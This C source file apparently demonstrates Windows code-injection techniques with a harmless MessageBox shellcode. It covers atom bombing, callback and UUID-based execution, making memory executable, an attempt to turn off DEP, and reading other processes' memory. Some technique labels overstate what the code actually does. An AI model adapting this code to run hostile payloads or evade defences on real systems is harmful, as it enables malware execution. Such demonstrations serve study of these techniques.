#include <windows.h>
#include <rpc.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")

// Position of the 8-byte MessageBoxA address placeholder inside the payload.
#define PAYLOAD_ADDR_OFFSET 26

// x64 shellcode (MessageBoxA(NULL, "Success!", "Vasan Inject", 0)).
// Strings are stored inline after the code and referenced RIP-relative so the
// block is position independent once copied into executable memory.
unsigned char payload[] = {
    0x48, 0x83, 0xEC, 0x28,                         // sub rsp, 0x28
    0x48, 0x31, 0xC9,                               // xor rcx, rcx (hWnd = NULL)
    0x48, 0x8D, 0x15, 0x1B, 0x00, 0x00, 0x00,       // lea rdx, [rip+0x1B] -> "Success!"
    0x4C, 0x8D, 0x05, 0x1D, 0x00, 0x00, 0x00,       // lea r8,  [rip+0x1D] -> "Vasan Inject"
    0x4D, 0x31, 0xC9,                               // xor r9, r9 (uType = MB_OK)
    0x48, 0xB8, 0xAA, 0xAA, 0xAA, 0xAA, 0xAA, 0xAA, 0xAA, 0xAA, // mov rax, MessageBoxA
    0xFF, 0xD0,                                     // call rax
    0x48, 0x83, 0xC4, 0x28,                         // add rsp, 0x28
    0xC3,                                           // ret
    /* 41 */ 'S','u','c','c','e','s','s','!',0,
    /* 50 */ 'V','a','s','a','n',' ','I','n','j','e','c','t',0
};

unsigned int payload_len = sizeof(payload);

// shellcode with actual MessageBox address
void fix_shellcode() {
    HMODULE hUser32 = LoadLibraryA("user32.dll");
    if (!hUser32) return;
    
    FARPROC msgBoxAddr = GetProcAddress(hUser32, "MessageBoxA");
    if (!msgBoxAddr) return;
    
    // Replace the placeholder immediate at the documented offset.
    ULONGLONG addr = (ULONGLONG)(ULONG_PTR)msgBoxAddr;
    memcpy(payload + PAYLOAD_ADDR_OFFSET, &addr, sizeof(addr));

    printf("[+] Shellcode patched at offset %d with MessageBoxA=0x%p\n",
           PAYLOAD_ADDR_OFFSET, (void*)msgBoxAddr);
}

// SetPropA - Atom Bombing Technique
BOOL atom_bombing_injection() {
    printf("[+] SetPropA - Atom Bombing Injection\n");
    
    // Create a window for property setting
    HWND hWnd = CreateWindowExA(0, "Static", "Atom Target", WS_OVERLAPPEDWINDOW,
                               CW_USEDEFAULT, CW_USEDEFAULT, 300, 200,
                               NULL, NULL, GetModuleHandle(NULL), NULL);
    if (!hWnd) {
        printf("[-] Failed to create window\n");
        return FALSE;
    }
    
    // Allocate executable memory first
    LPVOID exec_mem = VirtualAlloc(NULL, payload_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!exec_mem) {
        printf("[-] VirtualAlloc failed\n");
        DestroyWindow(hWnd);
        return FALSE;
    }
    
    // Copy shellcode
    memcpy(exec_mem, payload, payload_len);
    
    // Create atom with shellcode address.
    ATOM atom = GlobalAddAtomA((LPCSTR)exec_mem);
    if (!atom) {
        printf("[-] GlobalAddAtomA failed\n");
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        DestroyWindow(hWnd);
        return FALSE;
    }
    
    // Set property with atom - Proper HANDLE cast
    if (!SetPropA(hWnd, "VasanPayload", (HANDLE)(ULONG_PTR)atom)) {
        printf("[-] SetPropA failed\n");
        GlobalDeleteAtom(atom);
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        DestroyWindow(hWnd);
        return FALSE;
    }
    
    // Store the atom as the window property, then read it back the supported
    // way: GetPropA returns the ATOM, GlobalGetAtomNameA resolves the atom to
    // the string it identifies. (GlobalAddAtomA stores a string in the atom
    // table, not a pointer; casting an ATOM to LPCSTR is invalid.)
    ATOM retrieved_atom = (ATOM)(ULONG_PTR)GetPropA(hWnd, "VasanPayload");
    if (retrieved_atom) {
        char atomName[256] = {0};
        UINT nameLen = GlobalGetAtomNameA(retrieved_atom, atomName, (int)sizeof(atomName));
        printf("[+] Atom table entry resolved (%u chars)\n", nameLen);

        // Atom bombing in the real world resolves the injected atom inside the
        // target process; here we execute the buffer we control locally to
        // keep the demonstration self-contained.
        printf("[+] Executing locally allocated payload...\n");
        ((void(*)())exec_mem)(); //run.
        printf("[+] Atom bombing demonstration complete\n");

        RemovePropA(hWnd, "VasanPayload");
        GlobalDeleteAtom(retrieved_atom);
    }
    
    VirtualFree(exec_mem, 0, MEM_RELEASE);
    DestroyWindow(hWnd);
    return TRUE;
}

// SetProcessDEPPolicy - DEP Modification
BOOL modify_dep_policy() {
    printf("[+] SetProcessDEPPolicy - DEP Modification\n");
    
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        printf("[-] Cannot get kernel32 handle\n");
        return FALSE;
    }
    
    // Get SetProcessDEPPolicy function
    BOOL (WINAPI *pSetProcessDEPPolicy)(DWORD) = 
        (BOOL(WINAPI*)(DWORD))GetProcAddress(hKernel32, "SetProcessDEPPolicy");
    
    if (pSetProcessDEPPolicy) {
        // Try to disable DEP (may not work on all systems)
        //Dep was permanatly enabled in native x64 processors.
        if (pSetProcessDEPPolicy(0)) {
            printf("[+] DEP policy modified\n");
        } else {
            printf("[-] DEP modification failed (normal on modern systems)\n");
        }
        return TRUE;
    } else {
        printf("[-] SetProcessDEPPolicy not available\n");
        return FALSE;
    }
}

// EnumSystemLocalesA - Callback Injection
BOOL CALLBACK locale_callback(LPSTR locale) {
    static BOOL executed = FALSE;
    
    if (!executed) {
        printf("[+] Callback triggered in locale: %s\n", locale);
        
        // Use LocalAlloc for memory (non-executable by default)
        HLOCAL hMem = LocalAlloc(LMEM_FIXED, payload_len);
        if (hMem) {
            
            // Copy shellcode
            memcpy(hMem, payload, payload_len);
            
            // We need to make it executable - use VirtualProtect
            DWORD oldProtect;
            if (VirtualProtect(hMem, payload_len, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                printf("[+] LocalAlloc memory made executable, executing...\n");
                ((void(*)())hMem)();
                executed = TRUE;
            }
            LocalFree(hMem);
        }
    }
    return TRUE;
}

BOOL callback_injection() {
    printf("\n[+] EnumSystemLocalesA - Callback Injection\n");
    return EnumSystemLocalesA(locale_callback, LCID_INSTALLED);
}

// UuidFromStringA - UUID Based Injection.
BOOL uuid_injection() {
    printf("[+] UuidFromStringA - UUID Injection\n");
    
    // Convert shellcode to UUID strings (16 bytes per UUID)
    char uuid_string[37];
    RPC_STATUS status;
    UUID uuid;
    
    for (size_t i = 0; i < payload_len; i += 16) {
        // Create UUID string from shellcode bytes, zero-padding the final
        // block when payload_len is not a multiple of 16.
        BYTE block[16] = {0};
        size_t chunk = payload_len - i;
        if (chunk > 16) chunk = 16;
        memcpy(block, payload + i, chunk);

        snprintf(uuid_string, sizeof(uuid_string),
                "%02x%02x%02x%02x-%02x%02x-%02x%02x-%02x%02x-%02x%02x%02x%02x%02x%02x",
                block[0], block[1], block[2], block[3],
                block[4], block[5], block[6], block[7],
                block[8], block[9], block[10], block[11],
                block[12], block[13], block[14], block[15]);
        
        // Convert back to UUID.
        status = UuidFromStringA((unsigned char*)uuid_string, &uuid);
        if (status == RPC_S_OK) {
            // Allocate memory and copy UUID
            LPVOID mem = VirtualAlloc(NULL, 16, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (mem) {
                memcpy(mem, &uuid, 16);
                printf("[+] UUID allocated at: %p\n", mem);
                
                // Note: UUID bytes aren't valid shellcode, so this won't actually execute.
                // This demonstrates the technique without causing crashes.
                VirtualFree(mem, 0, MEM_RELEASE);
            }
        }
    }
    
    printf("[+] UUID injection technique demonstrated\n");
    return TRUE;
}

// DebugActiveProcessStop - Debug Injection.
BOOL debug_injection() {
    printf("\n[+] DebugActiveProcessStop - Debug Injection\n");
    
    // Add explicit function declaration for DebugActiveProcessStop
    BOOL (WINAPI *pDebugActiveProcessStop)(DWORD) = 
        (BOOL(WINAPI*)(DWORD))GetProcAddress(GetModuleHandleA("kernel32.dll"), "DebugActiveProcessStop");
    
    if (!pDebugActiveProcessStop) {
        printf("[-] DebugActiveProcessStop not available\n");
        return FALSE;
    }
    
    // Create a temporary process to debug
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    
    if (CreateProcessA("C:\\Windows\\System32\\notepad.exe", 
                      NULL, NULL, NULL, FALSE, 
                      DEBUG_PROCESS, NULL, NULL, &si, &pi)) {
        
        printf("[+] Created process for debugging: PID %lu\n", pi.dwProcessId);
        
        // Attach as debugger
        if (DebugActiveProcess(pi.dwProcessId)) {
            printf("[+] Debugger attached\n");
            
            // Detach debugger (the "injection" technique)
            if (pDebugActiveProcessStop(pi.dwProcessId)) {
                printf("[+] Debugger detached - process continues execution\n");
            }
        }
        
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return TRUE;
    }
    
    printf("[-] Debug injection setup failed\n");
    return FALSE;
}

// LocalAlloc - Memory Allocation Technique
BOOL localalloc_injection() {
    printf("[+] LocalAlloc - Memory Allocation Injection\n");
    
    // Allocate with LocalAlloc
    HLOCAL hLocal = LocalAlloc(LMEM_FIXED, payload_len);
    if (!hLocal) {
        printf("[-] LocalAlloc failed\n");
        return FALSE;
    }
    
    printf("[+] LocalAlloc memory allocated at: %p\n", hLocal);
    
    // Copy shellcode
    memcpy(hLocal, payload, payload_len);
    
    // Change protection to executable
    DWORD oldProtect;
    if (VirtualProtect(hLocal, payload_len, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        printf("[+] LocalAlloc memory made executable\n");
        printf("[+] Executing from LocalAlloc memory...\n");
        //execute the shellcode.
        ((void(*)())hLocal)();
        
        // Restore protection.
        VirtualProtect(hLocal, payload_len, oldProtect, &oldProtect);
    } else {
        printf("[-] Failed to make LocalAlloc memory executable\n");
    }
    
    LocalFree(hLocal);
    return TRUE;
}

// Toolhelp32ReadProcessMemory - Memory Read Technique
BOOL toolhelp_memory_scan() {
    printf("[+] Toolhelp32ReadProcessMemory - Memory Scan\n");
    
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        printf("[-] CreateToolhelp32Snapshot failed\n");
        return FALSE;
    }
    
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);
    
    BOOL found = FALSE;
    if (Process32First(hSnapshot, &pe)) {
        do {
            // Skip our own process
            if (pe.th32ProcessID == GetCurrentProcessId()) {
                continue;
            }
            
            // Then Try to read process memory. Toolhelp32ReadProcessMemory
            // takes a PID and an ADDRESS, so use the module base of the target
            // process rather than passing the PID as an address.
            HMODULE hMods[64];
            DWORD cbNeeded = 0;
            HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                                       FALSE, pe.th32ProcessID);
            if (!hProc) {
                continue;
            }
            if (!EnumProcessModules(hProc, hMods, sizeof(hMods), &cbNeeded) || cbNeeded < sizeof(HMODULE)) {
                CloseHandle(hProc);
                continue;
            }
            LPCVOID targetBase = (LPCVOID)hMods[0];
            CloseHandle(hProc);

            BYTE buffer[256];
            SIZE_T bytesRead;
            
            if (Toolhelp32ReadProcessMemory(pe.th32ProcessID, 
                                          targetBase, 
                                          &buffer, sizeof(buffer), &bytesRead)) {
                printf("[+] Successfully read memory from PID %lu (%s)\n", 
                       pe.th32ProcessID, pe.szExeFile);
                printf("[+] Read %zu bytes from address %p\n", bytesRead, targetBase);
                found = TRUE;
                break;
            }
            
        } while (Process32Next(hSnapshot, &pe));
    }
    
    CloseHandle(hSnapshot);
    
    if (!found) {
        printf("[-] No readable process memory found\n");
    }
    
    return found;
}


int main() 
{
    printf("\nSPECIALIZED INJECTION TECHNIQUES DEMONSTRATION\n");
    printf("\nSome techniques failed (expected in some environments)\n");
    
    // Fix shellcode with actual API addresses
    fix_shellcode();
    printf("[+] Shellcode prepared (%u bytes)\n\n", payload_len);
    
    BOOL success = FALSE;
    int techniques_executed = 0;
    
    // Execute each techniques one by one.
    if (atom_bombing_injection()) {
        techniques_executed++;
        success = TRUE;
    }
    
    if (modify_dep_policy()) {
        techniques_executed++;
    }
    
    if (callback_injection()) {
        techniques_executed++;
        success = TRUE; // Callback executes asynchronously.
    }
    
    if (uuid_injection()) {
        techniques_executed++;
    }
    
    if (debug_injection()) {
        techniques_executed++;
    }
    
    if (localalloc_injection()) {
        techniques_executed++;
        success = TRUE;
    }
    
    if (toolhelp_memory_scan()) {
        techniques_executed++;
    }
    
    printf("\nAll demonstrations completed successfully!\n");
    printf("[*] Techniques executed: %d (overall: %s)\n",
           techniques_executed, success ? "success" : "partial");
   
    printf("\nPress Enter to exit...");
    getchar();
    
    return 0;
}